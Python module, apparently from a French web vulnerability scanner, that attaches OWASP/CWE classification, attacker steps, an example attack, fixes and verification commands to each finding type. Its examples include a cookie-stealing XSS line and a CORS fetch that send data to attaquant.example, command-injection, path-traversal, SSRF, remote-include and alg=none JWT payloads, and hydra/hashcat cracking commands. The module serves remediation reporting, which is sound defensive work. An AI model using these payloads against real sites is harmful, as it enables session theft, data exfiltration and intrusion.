"""Fiche « attaque et solution » de chaque résultat : classement OWASP/CWE, étapes de l'attaquant,
exemple illustratif, impact, correctif prêt à copier et commande de vérification.

Les exemples sont volontairement inoffensifs (preuve de concept) et servent à reproduire puis vérifier
le problème sur un site que vous possédez ou êtes autorisé à tester."""
from __future__ import annotations

import re
from dataclasses import dataclass
from urllib.parse import quote, urlparse

from .models import Finding

A01 = "A01:2025 Contrôle d'accès défaillant"
A02 = "A02:2025 Mauvaise configuration"
A03 = "A03:2025 Chaîne d'approvisionnement logicielle"
A04 = "A04:2025 Défaillances cryptographiques"
A05 = "A05:2025 Injection"
A06 = "A06:2025 Conception non sécurisée"
A07 = "A07:2025 Authentification défaillante"
A08 = "A08:2025 Intégrité des logiciels et des données"
A10 = "A10:2025 Gestion des erreurs et exceptions"

QUICK, MEDIUM, HEAVY = "Rapide (moins d'1 h)", "Moyen (quelques heures)", "Important (plusieurs jours)"


@dataclass(frozen=True)
class Play:
    owasp: str
    cwe: str
    effort: str
    impact: str
    steps: tuple[str, ...]
    example: str
    fix: str
    verify: str


def P(owasp, cwe, effort, impact, steps, example, fix, verify) -> Play:
    return Play(owasp, cwe, effort, impact, tuple(steps), example, fix, verify)


HEAD = 'curl -sI "{url}"'

# préfixe d'identifiant -> fiche (le préfixe le plus long l'emporte)
PLAYS: dict[str, Play] = {
    "HDR-HSTS": P(A04, "CWE-319", QUICK, "Interception d'identifiants et de sessions sur un réseau non fiable.",
        ["La victime se connecte à un Wi-Fi contrôlé par l'attaquant.", "Elle tape « {host} » sans https://.",
         "L'attaquant répond lui-même en HTTP et relaie le site en retirant les liens https.", "Il lit le mot de passe et le cookie de session."],
        "Victime -> http://{host}/   (en clair)\nAttaquant <-> https://{host}/  (il relaie et lit tout)",
        '# nginx\nadd_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;', HEAD),
    "HDR-CSP": P(A02, "CWE-693", MEDIUM, "Toute injection de script devient directement exploitable.",
        ["L'attaquant trouve un champ ou un paramètre affiché sans échappement.", "Il y place une balise script qui charge son code.",
         "Sans CSP, le navigateur l'exécute et envoie les données de la page vers son serveur."],
        '<script src="https://attaquant.example/vol.js"></script>',
        "# nginx : commencez en mode observation, puis retirez « -Report-Only »\n"
        "add_header Content-Security-Policy-Report-Only \"default-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'self'\" always;", HEAD),
    "HDR-CLICKJACK": P(A02, "CWE-1021", QUICK, "Actions validées par la victime à son insu.",
        ["L'attaquant crée une page « Gagnez un cadeau ».", "Il superpose votre site dans une iframe transparente.",
         "La victime connectée clique sur le faux bouton et valide l'action réelle de votre site."],
        '<iframe src="{url}" style="opacity:0; position:absolute; top:0; left:0; width:100%; height:100%"></iframe>\n<button>Cliquez pour gagner</button>',
        '# nginx\nadd_header X-Frame-Options "DENY" always;\nadd_header Content-Security-Policy "frame-ancestors \'none\'" always;', HEAD),
    "HDR-NOSNIFF": P(A02, "CWE-693", QUICK, "Un fichier téléversé peut s'exécuter comme un script.",
        ["L'attaquant téléverse un « avatar.txt » contenant du JavaScript.", "Il fait charger ce fichier comme script.", "Le navigateur devine le type et l'exécute."],
        '<script src="/uploads/avatar.txt"></script>', '# nginx\nadd_header X-Content-Type-Options "nosniff" always;', HEAD),
    "HDR-REFERRER": P(A02, "CWE-200", QUICK, "Fuite de jetons et de données personnelles vers des tiers.",
        ["Une URL contient un jeton (réinitialisation de mot de passe).", "La page charge une ressource tierce ou un lien externe.", "Le tiers lit l'URL complète dans l'en-tête Referer."],
        "Referer: https://{host}/reset?token=8f3a…", '# nginx\nadd_header Referrer-Policy "strict-origin-when-cross-origin" always;', HEAD),
    "HDR-PERMISSIONS": P(A02, "CWE-693", QUICK, "Accès abusif à la caméra, au micro ou à la position.",
        ["Un script tiers est compromis.", "Il demande la géolocalisation au nom de votre site."],
        "navigator.geolocation.getCurrentPosition(envoyerAuPirate)",
        '# nginx\nadd_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;', HEAD),
    "HDR-DISCLOSURE": P(A02, "CWE-200", QUICK, "Ciblage d'exploits connus facilité.",
        ["L'attaquant lit les en-têtes de réponse.", "Il cherche les CVE de la version annoncée.", "Il lance l'exploit correspondant."],
        HEAD + "\n# Server: Apache/2.4.29 …", "# nginx : server_tokens off;\n# Apache : ServerTokens Prod\n# PHP : expose_php = Off", HEAD),
    "COOKIE": P(A07, "CWE-614 / CWE-1004", QUICK, "Vol de session et prise de contrôle du compte.",
        ["L'attaquant trouve une XSS ou écoute le réseau.", "Il récupère le cookie (document.cookie, ou trafic HTTP en clair).",
         "Il recopie le cookie dans son navigateur et il est connecté à la place de la victime."],
        "<script>new Image().src='https://attaquant.example/c?'+encodeURIComponent(document.cookie)</script>",
        "# PHP (php.ini)\nsession.cookie_secure = 1\nsession.cookie_httponly = 1\nsession.cookie_samesite = Lax",
        HEAD + "\n# Set-Cookie doit contenir : Secure; HttpOnly; SameSite=Lax"),
    "CORS": P(A01, "CWE-942", QUICK, "Lecture des données d'un utilisateur connecté depuis un site tiers.",
        ["L'attaquant héberge une page malveillante.", "La victime connectée à votre site la visite.",
         "Le script de la page appelle votre API avec les cookies de la victime et lit la réponse."],
        "fetch('{url}', {credentials:'include'})\n  .then(r => r.text())\n  .then(d => navigator.sendBeacon('https://attaquant.example/x', d))",
        "# nginx : liste blanche d'origines\nmap $http_origin $cors_ok { default \"\"; \"https://app.{host}\" $http_origin; }\nadd_header Access-Control-Allow-Origin $cors_ok always;\nadd_header Vary Origin always;",
        'curl -sI -H "Origin: https://evil.example" "{url}"\n# evil.example ne doit plus apparaître dans la réponse'),
    "TLS": P(A04, "CWE-326", QUICK, "Échanges lisibles ou modifiables par un intermédiaire.",
        ["L'attaquant se place sur le chemin réseau (Wi-Fi, routeur).", "Il exploite l'absence de HTTPS, le certificat invalide ou le protocole faible.", "Il lit ou modifie les données échangées."],
        "openssl s_client -connect {host}:443 -servername {host}",
        "# Certificat : sudo certbot --nginx\n# nginx\nssl_protocols TLSv1.2 TLSv1.3;\nserver { listen 80; return 301 https://$host$request_uri; }",
        "openssl s_client -connect {host}:443 -servername {host} -brief"),
    "EXPO": P(A02, "CWE-538", QUICK, "Fuite d'informations ou de secrets menant à une compromission.",
        ["Des robots demandent en boucle les fichiers sensibles connus.", "Le fichier répond : l'attaquant le télécharge.", "Il réutilise les identifiants, le code ou les chemins trouvés."],
        'curl "{url}"', "# nginx\nlocation ~ /\\.(?!well-known) { deny all; }\n# et retirez le fichier de la racine web",
        HEAD + "\n# attendu : 403 ou 404"),
    "EXPO-ADMIN": P(A07, "CWE-307", MEDIUM, "Accès à l'administration par force brute.",
        ["L'attaquant découvre la page d'administration.", "Il teste des mots de passe issus de fuites.", "Il prend le contrôle du site."],
        "admin : admin123, Password2024, {host}2024 …", "# nginx\nlocation /admin { allow 203.0.113.10; deny all; }\n# + double authentification et fail2ban", HEAD),
    "SRV-": P(A03, "CWE-1104", MEDIUM, "Selon la CVE : prise de contrôle du serveur, fuite de données ou déni de service.",
        ["L'attaquant relève la version dans les en-têtes ou les pages d'erreur.", "Il consulte la liste des CVE et les exploits publics.", "Il exploite celle qui correspond aux modules actifs."],
        HEAD, "# Ubuntu / Debian\nsudo apt update && sudo apt upgrade\n# puis redémarrer le service", "nginx -v ; apache2 -v ; php -v ; openssl version"),
    "CVE-": P(A03, "CWE-1395", MEDIUM, "Exécution de script chez vos visiteurs via une bibliothèque vulnérable.",
        ["L'attaquant identifie la bibliothèque et sa version dans le code source.", "Il reprend la preuve de concept publiée pour la CVE.", "Il l'adapte à un champ de votre site."],
        "// dans la console du navigateur\njQuery.fn.jquery", "npm audit && npm update\n# ou remplacez le fichier par la dernière version stable",
        "# relancez WebScan : la bibliothèque ne doit plus être signalée"),
    "PORT-": P(A02, "CWE-284", QUICK, "Accès direct à un service (base de données, administration).",
        ["L'attaquant scanne les ports du serveur.", "Il se connecte au service exposé.", "Il essaie un accès sans mot de passe, la force brute ou une CVE du service."],
        "nmap -sV {host}", "sudo ufw deny <port>\n# base de données : bind-address = 127.0.0.1", "nmap -p <port> {host}\n# attendu : filtered ou closed"),
    "CFG-": P(A02, "CWE-16", QUICK, "Configuration qui facilite une autre attaque.",
        ["L'attaquant repère la faiblesse de configuration.", "Il la combine à une autre faille pour obtenir davantage."],
        'curl -i -X OPTIONS "{url}"', "# Désactivez la fonctionnalité inutile (voir les conseils ci-dessus)", HEAD),
    "CFG-ERRORS": P(A10, "CWE-209", QUICK, "Révélation de code, de requêtes et de secrets.",
        ["L'attaquant envoie des valeurs inattendues (texte à la place d'un nombre).", "La page d'erreur détaille la pile, la requête et les chemins.", "Il construit une attaque précise."],
        'curl "{url}?id=%27"', "# Django : DEBUG = False\n# PHP : display_errors = Off\n# Laravel : APP_DEBUG=false", 'curl "{url}?id=%27"\n# attendu : page d\'erreur générique'),
    "CFG-MIXED": P(A04, "CWE-319", QUICK, "Script remplaçable en transit, contrôle de la page.",
        ["Un script est chargé en http:// sur une page https://.", "L'attaquant sur le réseau le remplace par le sien."],
        '<script src="http://cdn.example/app.js"></script>', "Content-Security-Policy: upgrade-insecure-requests", HEAD),
    "CFG-THIRDPARTY": P(A08, "CWE-353", QUICK, "Code malveillant sur toutes les pages si le fournisseur est piraté.",
        ["L'attaquant compromet le CDN tiers.", "Il modifie le fichier JavaScript.", "Tous vos visiteurs exécutent le code (vol de cartes type Magecart)."],
        '<script src="https://cdn-tiers.example/lib.js"></script>  <!-- sans integrity -->',
        '<script src="https://cdn-tiers.example/lib.js" integrity="sha384-…" crossorigin="anonymous"></script>',
        "openssl dgst -sha384 -binary lib.js | openssl base64 -A"),
    "INJ-XSS": P(A05, "CWE-79", MEDIUM, "Vol de session, faux formulaire de connexion, actions au nom de la victime.",
        ["L'attaquant forge un lien vers votre site avec un script dans le paramètre « {param} ».", "Il l'envoie par e-mail ou message.",
         "La victime clique : le script s'exécute sur votre domaine.", "Le script envoie son cookie ou affiche un faux formulaire."],
        "{url}\n# preuve inoffensive : {param}=<script>alert(document.domain)</script>",
        "# PHP\necho htmlspecialchars($v, ENT_QUOTES, 'UTF-8');\n// JavaScript\nel.textContent = v;   // jamais innerHTML",
        'curl "{url}"\n# la charge doit revenir échappée (&lt;script&gt;)'),
    "INJ-DOMXSS": P(A05, "CWE-79", MEDIUM, "Exécution de script chez la victime sans trace côté serveur.",
        ["Le JavaScript lit location.hash ou un paramètre.", "L'attaquant place sa charge après # dans un lien.", "Le script l'écrit dans la page et le navigateur l'exécute."],
        "https://{host}/#<img src=x onerror=alert(document.domain)>", "el.textContent = valeur;\n// si du HTML est nécessaire\nel.innerHTML = DOMPurify.sanitize(valeur);",
        "# ouvrez l'exemple dans un navigateur : aucune alerte ne doit apparaître"),
    "INJ-SQLI": P(A05, "CWE-89", MEDIUM, "Vol de toute la base, contournement de connexion, modification des données.",
        ["L'attaquant ajoute une apostrophe au paramètre « {param} » et observe une erreur SQL.", "Il détermine le nombre de colonnes.",
         "Il lit les tables avec UNION SELECT ou automatise avec sqlmap.", "Il récupère comptes et mots de passe hachés."],
        "{url}\n# {param}=1'            -> erreur SQL\n# {param}=1 OR 1=1     -> tous les enregistrements",
        "// PHP PDO\n$st = $pdo->prepare('SELECT * FROM t WHERE id = ?');\n$st->execute([$id]);\n# Python\ncursor.execute('SELECT * FROM t WHERE id = %s', (id,))",
        'curl "{url}"\n# attendu : aucune erreur SQL, réponse normale ou 400'),
    "AGG-SQLI": P(A05, "CWE-89", MEDIUM, "Extraction de la base même sans message d'erreur.",
        ["L'attaquant compare la réponse à une condition vraie puis fausse (ou mesure le délai).", "Il pose des questions oui/non à la base.", "sqlmap reconstitue toutes les données."],
        "{param}=1 AND 1=1   -> page normale\n{param}=1 AND 1=2   -> page différente",
        "$st = $pdo->prepare('SELECT * FROM t WHERE id = ?');\n$st->execute([$id]);", "# relancez avec --profile pentest --aggressive"),
    "AGG-CMDI": P(A05, "CWE-78", MEDIUM, "Exécution de commandes : contrôle total du serveur.",
        ["L'attaquant ajoute un séparateur shell au paramètre « {param} ».", "La commande « id » répond : il a l'exécution de code.", "Il installe un accès persistant et pivote vers le réseau interne."],
        "{param}=127.0.0.1;id\n# uid=33(www-data) …", "# Python\nsubprocess.run(['ping', '-c', '1', host], shell=False, check=True)\n// PHP : validez avec filter_var($host, FILTER_VALIDATE_IP) puis escapeshellarg()",
        "# relancez avec --profile pentest --aggressive"),
    "INJ-REDIRECT": P(A01, "CWE-601", QUICK, "Hameçonnage crédible à partir de votre domaine.",
        ["L'attaquant envoie un lien qui commence par votre domaine.", "Le paramètre « {param} » redirige vers son faux site.", "La victime y saisit son mot de passe."],
        "https://{host}/…?{param}=https://faux-{host}.example/login",
        "if not next.startswith('/') or next.startswith(('//', '/\\\\')):\n    next = '/'", 'curl -sI "{url}"\n# Location ne doit pas pointer hors de {host}'),
    "SSRF": P(A01, "CWE-918", MEDIUM, "Accès au réseau interne et vol des clés cloud.",
        ["L'attaquant remplace l'URL attendue par une adresse interne.", "Votre serveur fait la requête à sa place.", "Il lit les métadonnées cloud ou un service d'administration interne."],
        "{param}=http://127.0.0.1:8080/admin\n{param}=http://169.254.169.254/latest/meta-data/",
        "ip = ipaddress.ip_address(socket.gethostbyname(host))\nif host not in ALLOWED_HOSTS or not ip.is_global:\n    abort(400)\nrequests.get(url, allow_redirects=False, timeout=5)",
        "# l'adresse interne doit être refusée (400)"),
    "TRAV": P(A01, "CWE-22", MEDIUM, "Lecture du code source, de la configuration et des secrets.",
        ["L'attaquant remplace la valeur de « {param} » par ../../../../etc/passwd.", "Il lit ensuite la configuration (mots de passe de base de données).", "Il utilise ces secrets pour aller plus loin."],
        "{param}=../../../../etc/passwd",
        "base = Path('/var/www/files').resolve()\ncible = (base / nom).resolve()\nif not cible.is_relative_to(base):\n    abort(403)",
        "# relancez WebScan : TRAV-LFI doit disparaître"),
    "INC-": P(A05, "CWE-98", MEDIUM, "Lecture du code source, voire exécution de code sur le serveur.",
        ["L'attaquant voit que « {param} » désigne la page ou le fichier à inclure.", "Il lit le code source avec php://filter.",
         "S'il peut inclure une URL ou un flux data://, son code PHP s'exécute sur votre serveur."],
        "{param}=php://filter/convert.base64-encode/resource=index.php\n{param}=http://attaquant.example/code.txt",
        "; php.ini\nallow_url_include = Off\nallow_url_fopen = Off\n\n<?php\n$pages = ['accueil' => 'accueil.php', 'contact' => 'contact.php'];\ninclude __DIR__ . '/pages/' . ($pages[$_GET['page'] ?? 'accueil'] ?? '404.php');",
        "# relancez avec --profile pentest : aucun résultat INC- ne doit rester"),
    "CSRF": P(A01, "CWE-352", MEDIUM, "Actions exécutées au nom d'un utilisateur connecté.",
        ["L'attaquant copie votre formulaire sur son site avec ses propres valeurs.", "La victime connectée visite la page.", "Le formulaire s'envoie seul avec ses cookies."],
        '<form action="{url}" method="post" id="f">\n  <input name="email" value="pirate@attaquant.example">\n</form>\n<script>f.submit()</script>',
        "# Django : {% csrf_token %}\n# Laravel : @csrf\n# Cookie : SameSite=Lax", "# un POST sans jeton doit répondre 403"),
    "API-": P(A02, "CWE-200", QUICK, "Cartographie complète de l'API et de ses opérations sensibles.",
        ["L'attaquant demande les chemins connus de documentation.", "Il obtient la liste des routes et des modèles.", "Il teste les opérations oubliées ou mal protégées."],
        'curl "{url}"', "# Apollo : introspection: false\n# nginx\nlocation ~ ^/(swagger|api-docs) { allow 10.0.0.0/8; deny all; }", HEAD),
    "API-ACTUATOR": P(A02, "CWE-215", QUICK, "Fuite de mots de passe et de clés : compromission complète.",
        ["L'attaquant appelle /actuator/env ou /heapdump.", "Il extrait les mots de passe et jetons.", "Il se connecte aux bases et services."],
        'curl "{url}"', "management.endpoints.web.exposure.include=health,info", HEAD + "\n# attendu : 401, 403 ou 404"),
    "DESER": P(A08, "CWE-502", HEAVY, "Exécution de code à distance possible.",
        ["L'attaquant repère un objet sérialisé envoyé au client.", "Il fabrique un objet piégé (chaîne de gadgets).", "Le serveur le reconstruit et exécute le code."],
        "rO0AB…  (Java)\nO:4:\"User\":1:{…}  (PHP)", "// PHP\n$d = json_decode($input, true);\n// à défaut : unserialize($x, ['allowed_classes' => false]);",
        "# l'objet sérialisé ne doit plus circuler côté client"),
    "SECRET": P(A04, "CWE-798", MEDIUM, "Utilisation de vos services à vos frais ou accès aux données.",
        ["L'attaquant lit le code source ou le JavaScript.", "Il copie la clé.", "Il appelle le service directement avec vos droits."],
        "curl -s \"{url}\" | grep -Ei 'AKIA|AIza|sk_live|ghp_'",
        "1. Révoquer la clé\n2. En créer une nouvelle\n3. La garder côté serveur : os.environ['API_KEY']", "# gitleaks detect"),
    "AUTH-JWT": P(A07, "CWE-347 / CWE-613", MEDIUM, "Usurpation d'identité, y compris d'un administrateur.",
        ["L'attaquant décode son jeton (base64).", "Il change le rôle et, si alg=none est accepté, retire la signature.", "Le serveur le traite comme administrateur."],
        'en-tête : {"alg":"none"}\ncharge  : {"user":"bob","role":"admin"}',
        "jwt.decode(token, SECRET, algorithms=['HS256'], options={'require': ['exp']})", "# un jeton sans signature doit répondre 401"),
    "AUTH-LOGIN": P(A07, "CWE-307", MEDIUM, "Comptes pris par essais répétés de mots de passe.",
        ["L'attaquant récupère des listes d'identifiants issus de fuites.", "Un robot les essaie sur votre formulaire.", "Les comptes à mot de passe réutilisé tombent."],
        "POST /login  user=alice&pw=123456\nPOST /login  user=alice&pw=azerty …", "# nginx\nlimit_req_zone $binary_remote_addr zone=login:10m rate=5r/m;\nlocation = /login { limit_req zone=login burst=5; }",
        "# au-delà de 5 essais par minute : 429"),
    "ACCESS": P(A01, "CWE-639", MEDIUM, "Lecture ou modification des données d'autres utilisateurs.",
        ["L'attaquant crée un compte et note son identifiant dans l'URL.", "Il remplace « {param} » par le numéro voisin.", "Il parcourt tous les numéros avec un script."],
        "{url}\n# {param}=1, 2, 3, …",
        "obj = Invoice.query.filter_by(id=obj_id, owner_id=current_user.id).first_or_404()",
        "# avec le compte B, l'objet du compte A doit répondre 403 ou 404"),
    "MAIL-SPF": P(A02, "CWE-290", QUICK, "E-mails frauduleux envoyés au nom de votre domaine.",
        ["L'attaquant envoie un e-mail avec une adresse @{host} depuis son serveur.", "Sans SPF strict, le destinataire ne peut pas le rejeter.", "Vos clients reçoivent une fausse facture."],
        "De : facturation@{host}\nObjet : Votre paiement a échoué",
        'TXT  @   "v=spf1 include:<votre-fournisseur> -all"', "nslookup -type=TXT {host}"),
    "MAIL-DMARC": P(A02, "CWE-290", QUICK, "Usurpation de votre domaine dans les e-mails (hameçonnage).",
        ["L'attaquant usurpe l'expéditeur visible (From).", "Sans DMARC en rejet, le message arrive en boîte de réception."],
        "From: \"Support\" <support@{host}>",
        'TXT  _dmarc   "v=DMARC1; p=quarantine; rua=mailto:dmarc@{host}"\n; après observation : p=reject', "nslookup -type=TXT _dmarc.{host}"),
    "DISC-": P(A02, "CWE-200", QUICK, "Surface d'attaque élargie : pages d'administration, sauvegardes et fichiers de configuration exposés.",
        ["L'attaquant lance un outil de découverte par dictionnaire sur le site.", "Il obtient la liste des chemins qui répondent.",
         "Il attaque directement les pages d'administration, les sauvegardes et les fichiers de configuration trouvés."],
        "gobuster dir -u {url} -w liste.txt\n# /config.php (200), /backup/ (200), /admin/ (401)…",
        "# nginx : renvoyer 404 et bloquer les fichiers sensibles\nlocation ~* \\.(bak|old|sql|zip|config)$ { deny all; }\nlocation /admin { allow 203.0.113.10; deny all; }",
        "# relancez la découverte : les ressources sensibles ne doivent plus répondre"),
    "SSH-": P(A07, "CWE-326", MEDIUM, "Accès au serveur par force brute ou interception de la session SSH.",
        ["L'attaquant découvre le port SSH ouvert et relève la version.", "Il tente des mots de passe courants ou issus de fuites.",
         "Sur un protocole SSH-1 ou des algorithmes faibles, il peut aussi intercepter ou déchiffrer la session."],
        "ssh -vv user@{host}\nhydra -l root -P mots.txt ssh://{host}",
        "# /etc/ssh/sshd_config\nPasswordAuthentication no\nKexAlgorithms curve25519-sha256\nCiphers chacha20-poly1305@openssh.com,aes256-gcm@openssh.com\n# puis : systemctl restart sshd",
        "ssh -V ; ssh-audit {host}"),
    "TELNET-": P(A04, "CWE-319", QUICK, "Identifiants et commandes lisibles en clair sur le réseau.",
        ["L'attaquant se place sur le chemin réseau.", "Il capture le trafic Telnet (tcpdump/wireshark).", "Il lit le mot de passe administrateur et détourne la session."],
        "tcpdump -A -i any 'tcp port 23'",
        "# désactiver Telnet, installer SSH\nsystemctl disable --now telnet.socket\nufw deny 23",
        "nmap -p23 {host}\n# attendu : closed ou filtered"),
    "FTP-": P(A07, "CWE-287", QUICK, "Lecture (voire dépôt) de fichiers sans compte, et identifiants en clair.",
        ["L'attaquant se connecte au FTP.", "Il tente la connexion anonyme (anonymous / n'importe quoi).", "Il liste et télécharge les fichiers accessibles, ou dépose un fichier."],
        "ftp {host}\n> user anonymous\n> pass x@x.com",
        "# vsftpd.conf\nanonymous_enable=NO\n# préférez SFTP (via SSH) ; sinon FTPS explicite + restriction d'IP",
        "# une connexion anonyme doit être refusée (530)"),
    "HASH-": P(A02, "CWE-916", MEDIUM, "Cassage hors ligne des mots de passe et prise de contrôle des comptes.",
        ["L'attaquant récupère l'empreinte exposée (fichier .htpasswd, sauvegarde, code).", "Il la casse hors ligne avec hashcat/john, sans limite de tentatives.",
         "Il se connecte avec le mot de passe retrouvé, exactement comme l'utilisateur légitime."],
        "hashcat -m 100 hash.txt rockyou.txt\njohn --wordlist=rockyou.txt hash.txt",
        "# retirer l'empreinte du contenu public, réinitialiser le mot de passe,\n# et côté serveur hacher avec bcrypt/argon2 :\n# PHP : password_hash($pw, PASSWORD_BCRYPT)",
        "# l'empreinte ne doit plus apparaître dans aucune réponse ; MFA activée"),
    "SUBDO-TAKEOVER": P(A02, "CWE-350", MEDIUM, "Contenu malveillant servi sous votre nom de domaine.",
        ["L'attaquant trouve un sous-domaine avec un CNAME vers un service tiers abandonné.",
         "Il constate que le service répond « ressource non revendiquée ».",
         "Il recrée la ressource chez ce fournisseur et sert son propre contenu (hameçonnage, vol de cookies) sous votre domaine."],
        "dig CNAME sous-domaine.{host}\ncurl -s https://sous-domaine.{host}/   # réponse « no such app / bucket »",
        "# Supprimez l'enregistrement DNS inutilisé, ou reprenez la ressource chez le fournisseur.\n# Inventaire : subjack -w noms.txt -t 100  /  nuclei -t takeovers/",
        "dig CNAME sous-domaine.{host}\n# l'enregistrement a disparu, ou la ressource répond de nouveau normalement"),
    "SUBDO-SENSITIVE": P(A02, "CWE-668", MEDIUM, "Compromission d'un environnement interne exposé.",
        ["L'attaquant énumère les sous-domaines et repère dev/staging/admin.",
         "Il cible cet environnement, souvent moins durci (mots de passe par défaut, versions anciennes).",
         "Il y entre et récupère des données réelles ou pivote vers la production."],
        "# recon\ncurl -sI https://staging.{host}/",
        "# placez l'environnement derrière un VPN / filtrage IP\n# Apache : Require ip 203.0.113.0/24\n# ne copiez jamais les données de production en test",
        "curl -sI https://staging.{host}/   # attendu : inaccessible depuis Internet (403 / timeout)"),
    "SUBDO-": P(A02, "CWE-200", QUICK, "Surface d'attaque élargie par des sous-domaines oubliés.",
        ["L'attaquant collecte vos sous-domaines via la transparence des certificats et le DNS.",
         "Il teste chacun et attaque le plus faible (service oublié, mal configuré)."],
        "curl -s 'https://crt.sh/?q=%25.{host}&output=json' | jq -r '.[].name_value' | sort -u",
        "# recensez et retirez les sous-domaines inutiles (et leurs enregistrements DNS)\n# appliquez TLS + en-têtes + mises à jour à chacun",
        "# surveillez crt.sh pour détecter tout nouveau sous-domaine"),
    "PAGE-UNPROTECTED": P(A01, "CWE-284", MEDIUM, "Accès direct à l'administration ou aux données sans compte.",
        ["L'attaquant teste des chemins connus (/admin, /backup/, /.git/).",
         "La page répond 200 sans demander d'authentification.",
         "Il lit ou modifie les données, ou prend la main sur l'administration."],
        'curl -s "{url}"   # 200, aucune authentification demandée',
        "# exigez une authentification + contrôle d'accès côté serveur\n# nginx : location /admin { auth_basic \"Admin\"; allow 203.0.113.10; deny all; }",
        'curl -s -o /dev/null -w "%{http_code}" "{url}"   # attendu : 401/403 ou redirection connexion'),
    "PAGE-CLEARTEXT": P(A04, "CWE-319", QUICK, "Interception des identifiants saisis sur une page HTTP.",
        ["La victime ouvre la page de connexion en HTTP.", "L'attaquant sur le réseau lit le formulaire soumis.", "Il récupère l'identifiant et le mot de passe en clair."],
        "# capture réseau sur le chemin\ntcpdump -A -i any 'tcp port 80 and host {host}'",
        "# servez tout en HTTPS et redirigez\n# nginx : server { listen 80; return 301 https://$host$request_uri; }\nadd_header Strict-Transport-Security \"max-age=31536000; includeSubDomains\" always;",
        "curl -sI http://{host}/login   # attendu : 301 vers https://"),
    "PAGE-LEAK": P(A10, "CWE-200", QUICK, "Révélation de la structure interne ou de secrets.",
        ["L'attaquant ouvre la page sensible.", "Il y lit un listing de répertoire, une trace d'erreur ou un secret.", "Il s'en sert pour cibler une attaque ou se connecte directement avec le secret trouvé."],
        'curl -s "{url}"   # listing / trace d\'erreur / secret visible',
        "# désactivez l'indexation et le mode debug, retirez les secrets\n# Apache : Options -Indexes   |   Django : DEBUG = False",
        'curl -s "{url}"   # plus aucun listing, trace ni secret'),
    "PAGE-": P(A01, "CWE-284", QUICK, "Page sensible mal protégée, premier point testé par un attaquant.",
        ["L'attaquant teste les pages sensibles habituelles.", "Il exploite celle qui n'exige pas d'authentification ou qui divulgue une information."],
        'curl -sI "{url}"',
        "# authentification + HTTPS sur toutes les pages sensibles",
        'curl -s -o /dev/null -w "%{http_code}" "{url}"'),
    "NUCLEI": P(A02, "", MEDIUM, "Voir la description du modèle.", ["Voir la description : le modèle nuclei précise la vulnérabilité."], 'curl -i "{url}"',
        "# Suivez la correction indiquée par les références", "nuclei -u \"{url}\""),
    "ZAP": P(A02, "", MEDIUM, "Voir la description de l'alerte.", ["Voir la description de l'alerte ZAP."], 'curl -i "{url}"',
        "# Suivez la correction indiquée par les références", "# relancez le scan ZAP"),
    "TESTSSL": P(A04, "CWE-326", QUICK, "Affaiblissement du chiffrement TLS.", ["L'attaquant en interception exploite la faiblesse TLS signalée."],
        "openssl s_client -connect {host}:443", "# configuration : https://ssl-config.mozilla.org/", "testssl.sh {host}"),
}


def _safe_url(url: str) -> str:
    """URL sans guillemets, espaces ni caractères spéciaux du shell : les exemples sont destinés à être copiés."""
    return quote(url, safe=":/?&=%#._-~+,@[]")


def _param(f: Finding) -> str:
    m = re.search(r"paramètre « ([^»]+) »", f.title)
    return re.sub(r"[^\w.\[\]-]", "", m.group(1)) if m else "id"


def apply(f: Finding, target: str) -> None:
    if f.severity == "info":
        return
    prefix = max((p for p in PLAYS if f.id.startswith(p)), key=len, default=None)
    if prefix is None:
        return
    play = PLAYS[prefix]
    host = re.sub(r"[^A-Za-z0-9.:\[\]-]", "", urlparse(target).hostname or "")
    if prefix.startswith("MAIL-"):
        host = host.removeprefix("www.")
    values = {"{host}": host, "{url}": _safe_url(f.url or target), "{param}": _param(f)}
    pattern = re.compile("|".join(map(re.escape, values)))

    def fill(text: str) -> str:
        return pattern.sub(lambda m: values[m.group(0)], text)

    f.owasp, f.cwe, f.effort, f.impact = play.owasp, play.cwe, play.effort, play.impact
    f.steps = [fill(s) for s in play.steps]
    f.example, f.fix_code, f.verify = fill(play.example), fill(play.fix), fill(play.verify)
